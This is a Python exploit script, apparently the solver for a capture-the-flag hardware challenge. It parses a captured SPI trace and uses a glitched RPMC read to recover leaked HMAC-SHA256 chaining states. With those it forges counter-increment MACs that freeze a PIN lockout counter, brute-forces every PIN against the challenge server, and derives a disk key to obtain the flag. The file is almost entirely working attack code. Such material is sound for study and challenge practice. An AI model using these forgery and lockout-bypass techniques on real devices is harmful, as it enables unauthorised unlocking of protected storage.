#!/usr/bin/env python3


import argparse
import itertools
import os
import socket
import struct
import sys

OP_READ_DATA = 0x03
OP_CHIP_ID   = 0x9F
OP_STATUS    = 0x96
OP_RPMC_READ = 0x9C
OP_RPMC_INCR = 0x9B


#  SHA-256 / HMAC

K256 = [
0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,
0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,
0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,
0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,
0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,
0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,
0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,
0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2]
H0 = [0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19]


def rotr(x, n):
    return ((x >> n) | (x << (32 - n))) & 0xFFFFFFFF


def compress(h, block):
    w = list(struct.unpack(">16I", block)) + [0] * 48
    for i in range(16, 64):
        s0 = rotr(w[i - 15], 7) ^ rotr(w[i - 15], 18) ^ (w[i - 15] >> 3)
        s1 = rotr(w[i - 2], 17) ^ rotr(w[i - 2], 19) ^ (w[i - 2] >> 10)
        w[i] = (w[i - 16] + s0 + w[i - 7] + s1) & 0xFFFFFFFF
    a, b, c, d, e, f, g, hh = h
    for i in range(64):
        S1 = rotr(e, 6) ^ rotr(e, 11) ^ rotr(e, 25)
        ch = (e & f) ^ ((~e & 0xFFFFFFFF) & g)
        t1 = (hh + S1 + ch + K256[i] + w[i]) & 0xFFFFFFFF
        S0 = rotr(a, 2) ^ rotr(a, 13) ^ rotr(a, 22)
        maj = (a & b) ^ (a & c) ^ (b & c)
        t2 = (S0 + maj) & 0xFFFFFFFF
        hh = g; g = f; f = e; e = (d + t1) & 0xFFFFFFFF
        d = c; c = b; b = a; a = (t1 + t2) & 0xFFFFFFFF
    return [(x + y) & 0xFFFFFFFF for x, y in zip(h, [a, b, c, d, e, f, g, hh])]


def sha256(msg):
    h = list(H0)
    ml = len(msg)
    msg = msg + b"\x80" + b"\x00" * ((55 - ml) % 64) + struct.pack(">Q", ml * 8)
    for i in range(0, len(msg), 64):
        h = compress(h, msg[i:i + 64])
    return struct.pack(">8I", *h)


def sha256_from_state(state, data, prior_len):
    """Continue SHA-256 from a known 8-word chaining state over `data`."""
    h = list(state)
    i = 0
    while i + 64 <= len(data):
        h = compress(h, data[i:i + 64]); i += 64
    rem = data[i:]
    total = prior_len + len(data)
    rem = rem + b"\x80" + b"\x00" * ((55 - len(rem)) % 64) + struct.pack(">Q", total * 8)
    for j in range(0, len(rem), 64):
        h = compress(h, rem[j:j + 64])
    return struct.pack(">8I", *h)


class Hmacro:
    """HMAC-SHA256 from a leaked OTP key or leaked block chaining states."""
    def __init__(self, key=None, si=None, so=None):
        self.key = key
        self.si = si
        self.so = so

    def mac(self, msg):
        if self.key is not None:
            k = self.key
            if len(k) > 64:
                k = sha256(k)
            k = k + b"\x00" * (64 - len(k))
            ip = bytes(b ^ 0x36 for b in k)
            op = bytes(b ^ 0x5c for b in k)
            return sha256(op + sha256(ip + msg))
        # leaked chaining states are stored as native little-endian words
        si = struct.unpack("<8I", self.si)
        so = struct.unpack("<8I", self.so)
        inner = sha256_from_state(si, msg, 64)
        return sha256_from_state(so, inner, 64)


def le32(x):
    return struct.pack("<I", x & 0xFFFFFFFF)


def msg_read(ctr, value, nonce):
    return bytes([OP_RPMC_READ, ctr]) + le32(value) + nonce


def msg_incr(ctr, value, nonce):
    return bytes([OP_RPMC_INCR, ctr]) + le32(value) + nonce





_M64 = (1 << 64) - 1
_MUL1 = 0xBF58476D1CE4E5B9
_MUL2 = 0x94D049BB133111EB
_SALT = [
    0x243F6A8885A308D3, 0x13198A2E03707344, 0xA4093822299F31D0, 0x082EFA98EC4E6C89,
    0x452821E638D01377, 0xBE5466CF34E90C6C, 0xC0AC29B7C97C50DD, 0x3F84D5B5B5470917,
    0x9216D5D98979FB1B, 0xD1310BA698DFB5AC, 0x2FFD72DBD01ADFB7, 0xB8E1AFED6A267E96,
    0xBA7C9045F12C7F99, 0x24A19947B3916CF7, 0x0801F2E2858EFC16, 0x636920D871574E69,
]


def _splitmix(z):
    z &= _M64
    z ^= z >> 30
    z = (z * _MUL1) & _M64
    z ^= z >> 27
    z = (z * _MUL2) & _M64
    z ^= z >> 31
    return z & _M64


def _rotl(z, n):
    n &= 63
    z &= _M64
    return ((z << n) | (z >> ((64 - n) & 63))) & _M64


def key_disk(a, b, c, d):
    s = [a & _M64, b & _M64, c & _M64, d & _M64]
    s[0] ^= _SALT[0]; s[1] ^= _SALT[5]; s[2] ^= _SALT[10]; s[3] ^= _SALT[15]
    for r in range(12):
        k = _SALT[(r + (r >> 2)) & 15]
        s[0] = _splitmix((s[0] + s[3] + k) & _M64)
        s[1] = _splitmix((_rotl(s[1], 13) + s[0]) & _M64)
        s[2] = _splitmix((_rotl(s[2], 7) + s[1]) & _M64)
        s[3] = _splitmix((_rotl(s[3], 17) + s[2]) & _M64)
    s[0] ^= s[2]
    s[1] ^= s[3]
    return [x & _M64 for x in s]




def _bits_to_bytes(bits):
    out = bytearray()
    for i in range(0, len(bits) - 7, 8):
        v = 0
        for j in range(8):
            v = (v << 1) | bits[i + j]
        out.append(v)
    return bytes(out)


def decode_capture(path):
    data = open(path, "rb").read()
    frames = []
    mosi, miso = [], []
    in_frame = False
    prev = 0
    for s in data:
        cs, clk = s & 1, (s >> 1) & 1
        if cs == 0:
            in_frame = True
            if prev == 0 and clk == 1:
                mosi.append((s >> 2) & 1)
                miso.append((s >> 3) & 1)
            prev = clk
        else:
            if in_frame:
                frames.append((mosi, miso))
                mosi, miso, in_frame, prev = [], [], False, 0

    REQ_LEN = {OP_READ_DATA: 5, OP_STATUS: 1, OP_CHIP_ID: 1,
               OP_RPMC_READ: 10, OP_RPMC_INCR: 42}
    out = []
    for mosi, miso in frames:
        req_full = _bits_to_bytes(mosi)
        r = REQ_LEN.get(req_full[0]) if req_full else None
        if r is None:
            out.append((req_full, b""))
            continue
        out.append((req_full[:r], _bits_to_bytes(miso[r * 8:])))
    return out


def recover_key(path):
    frames = decode_capture(path)
    print(f"[*] decoded {len(frames)} SPI frames")
    glitches = [(i, r) for i, (q, r) in enumerate(frames)
                if len(q) == 10 and q[0] == OP_RPMC_READ and len(r) == 64]
    if not glitches:
        raise RuntimeError("no 64-byte glitched response found in capture")
    i, r = glitches[0]
    SI, SO = r[0:32], r[32:64]
    print(f"[+] glitched RPMC_READ at frame {i}: response aliases the crypto "
          f"context (SI||SO, 64 bytes)")
    hm = Hmacro(si=SI, so=SO)
    print("[+] HMAC-SHA256 forgery primitive reconstructed from leaked states")
    return hm




class Wire:
    def __init__(self, host, port):
        self.s = socket.create_connection((host, port), timeout=60)
        self.s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        self.buf = b""

    def send(self, line):
        self.s.sendall((line + "\n").encode())

    def recv(self):
        while b"\n" not in self.buf:
            d = self.s.recv(4096)
            if not d:
                raise EOFError
            self.buf += d
        line, self.buf = self.buf.split(b"\n", 1)
        return line.decode().strip()


class Exploit:
    def __init__(self, host, port, hm):
        self.w = Wire(host, port)
        self.hm = hm
        self.pinlen = 4
        self.frozen = 0

    def probe(self):
        nonce = b"\x00" * 8
        self.w.send("RAW " + (bytes([OP_RPMC_READ, 0]) + nonce).hex())
        while True:
            line = self.w.recv()
            if line.startswith("RXR "):
                self.frozen = int.from_bytes(bytes.fromhex(line[4:])[0:4], "little")
                return

    def run(self):
        hello = self.w.recv()
        print(f"[*] {hello}")
        parts = hello.split()
        self.pinlen = int(parts[4])

        while True:
            line = self.w.recv()
            if line.startswith("TX "):
                self.w.send("FWD")
            elif line == "READY":
                break

        self.probe()
        print(f"[*] lockout counter (frozen) = {self.frozen}")

        cands = ("".join(c) for c in itertools.product("0123456789", repeat=self.pinlen))
        pin = next(cands)
        self.w.send("PIN " + pin)
        tried = 0
        while True:
            line = self.w.recv()
            if line.startswith("TX "):
                _, _, payload = line.split(" ", 2)
                cmd = bytes.fromhex(payload)
                if cmd[0] == OP_RPMC_INCR:
                    ctr, nonce = cmd[1], cmd[2:10]
                    nv = (self.frozen + 1) & 0xFFFFFFFF
                    self.w.send("PATCH " + (le32(nv) + self.hm.mac(msg_incr(ctr, nv, nonce))).hex())
                else:
                    self.w.send("FWD")
            elif line == "READY":
                pin = next(cands)
                self.w.send("PIN " + pin)
            elif line == "WRONG":
                tried += 1
                if tried % 1000 == 0:
                    print(f"    ... {tried} PINs tried")
            elif line.startswith("UNLOCKED"):
                print(f"[+] PIN = {pin}  ({tried} wrong guesses)")
            elif line.startswith("RECOVERY "):
                flag = self.solve_recovery(line.split(" ", 1)[1])
                if flag is not None:
                    return flag
            elif line in ("LOCKED", "TAMPER", "BYE", "BADPIN", "BADKEY"):
                raise RuntimeError(f"aborted: {line}")
            elif line.startswith("FLAG "):
                print(f"[+] FLAG: {line[5:]}")
                return line[5:]

    def solve_recovery(self, seed_hex):
        seed = list(struct.unpack("<4Q", bytes.fromhex(seed_hex)))
        k = key_disk(*seed)
        disk_key = struct.pack("<4Q", *k).hex()
        self._last_key = disk_key
        print(f"[*] device seed       = {seed_hex}")
        print(f"[*] disk key (OEM KDF)= {disk_key}")
        self.w.send("KEY " + disk_key)
        return None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=30001)
    ap.add_argument("--dist", default=os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "files"))
    args = ap.parse_args()

    hm = recover_key(os.path.join(args.dist, "capture.bin"))
    try:
        Exploit(args.host, args.port, hm).run()
    except (EOFError, ConnectionError, OSError) as e:
        print(f"[-] connection error: {e}")
        sys.exit(1)


if __name__ == "__main__":
    main()
